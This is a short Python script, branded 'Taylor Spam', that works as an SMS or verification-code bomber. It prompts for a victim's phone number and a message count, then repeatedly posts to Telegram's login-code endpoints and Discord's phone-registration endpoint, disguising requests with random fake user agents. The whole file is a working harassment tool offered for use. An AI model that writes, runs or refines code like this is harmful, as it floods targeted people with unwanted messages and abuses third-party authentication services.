import requests 
import fake_useragent
from pystyle import Colors, Colorate
import time
import subprocess
import os 

os.system('cls' if os.name == 'nt' else 'clear')
def main():
    banner = """

████████╗░█████╗░██╗░░░██╗██╗░░░░░░█████╗░██████╗░
╚══██╔══╝██╔══██╗╚██╗░██╔╝██║░░░░░██╔══██╗██╔══██╗
░░░██║░░░███████║░╚████╔╝░██║░░░░░██║░░██║██████╔╝
░░░██║░░░██╔══██║░░╚██╔╝░░██║░░░░░██║░░██║██╔══██╗
░░░██║░░░██║░░██║░░░██║░░░███████╗╚█████╔╝██║░░██║
░░░╚═╝░░░╚═╝░░╚═╝░░░╚═╝░░░╚══════╝░╚════╝░╚═╝░░╚═╝

    ░██████╗██████╗░░█████╗░███╗░░░███╗
    ██╔════╝██╔══██╗██╔══██╗████╗░████║
    ╚█████╗░██████╔╝███████║██╔████╔██║
    ░╚═══██╗██╔═══╝░██╔══██║██║╚██╔╝██║
    ██████╔╝██║░░░░░██║░░██║██║░╚═╝░██║
    ╚═════╝░╚═╝░░░░░╚═╝░░╚═╝╚═╝░░░░░╚═╝

    ╔══════════════════════════════════╗
    ║##################################║
    ║            [1] spam              ║
    ║                                  ║
    ║           [99] exit              ║
    ║##################################║
    ╚══════════════════════════════════╝
"""
    print(Colorate.Vertical(Colors.blue_to_red, banner))
    choice = input(Colorate.Horizontal(Colors.green_to_blue,'choose: '))

    if choice == "1":
        user = fake_useragent.UserAgent().random
        headers = {'user_agent' : user}
        number = int(input(Colorate.Horizontal(Colors.green_to_blue,'enter phone number -> ')))
        count = 0
        clv = int(input(Colorate.Horizontal(Colors.green_to_blue,'how many msg: ')))
        time.sleep(1)

        try:
          while count < clv:
            requests.post('https://my.telegram.org/auth/send_password', headers=headers, data={'phone' : number})
            requests.get('https://telegram.org/support?setln=ru', headers=headers)
            requests.post('https://my.telegram.org/auth/', headers=headers, data={'phone' : number})
            requests.post('https://my.telegram.org/auth/send_password', headers=headers, data={'phone' : number})
            requests.get('https://telegram.org/support?setln=ru', headers=headers)
            requests.post('https://my.telegram.org/auth/', headers=headers, data={'phone' : number})
            requests.post('https://discord.com/api/v9/auth/register/phone',headers=headers, data={"phone": number})
            count += 1
            print(Colorate.Horizontal(Colors.green_to_blue,'sended'))
        except Exception as e:
            print(Colorate.Horizontal(Colors.red_to_yellow,'Error',e))

    elif choice == "99":
        subprocess.run(['python','main.py'])

    else:
       exit()
if __name__ == "__main__":
    main()